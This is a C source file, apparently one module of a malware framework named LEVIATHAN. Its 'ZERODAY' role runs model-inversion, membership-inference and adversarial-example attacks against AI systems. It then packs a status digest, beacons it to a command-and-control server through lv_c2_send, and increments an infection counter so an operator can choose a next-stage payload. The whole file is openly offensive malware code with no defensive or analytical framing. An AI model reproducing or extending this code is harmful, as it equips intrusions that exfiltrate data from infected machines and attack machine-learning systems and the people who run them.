/*
 * LEVIATHAN — ZERODAY (Tier 3, Offense)
 * Research-heavy offensive role. Cycles the advanced AI-attack
 * subsystem (model inversion, membership inference, adversarial
 * examples) to prime g_state.ai_confidence so the operator-side
 * commander can pick a next-stage payload.
 *
 * This role does NOT ship a payload itself; it only produces a digest
 * describing which attack strategies produced actionable output.
 */

#include "../include/roles.h"

extern void ad_model_inversion(void);
extern void ad_membership_inference(void);
extern void ad_adversarial_examples(void);

void lv_role_zeroday(void) {
    ad_model_inversion();
    ad_membership_inference();
    ad_adversarial_examples();

    u8 digest[16];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x5A444159;       /* "ZDAY" */
    p += 4;
    /* Clamp ai_confidence to a 0..255 certificate byte. */
    float conf = g_state.ai_confidence;
    if (conf < 0.0f) conf = 0.0f;
    if (conf > 1.0f) conf = 1.0f;
    digest[p++] = (u8)(conf * 255.0f);
    *(u32 *)(digest + p) = g_state.mod_count;
    p += 4;
    lv_c2_send(digest, p);

    InterlockedIncrement((volatile LONG *)&g_state.infection_count);
}
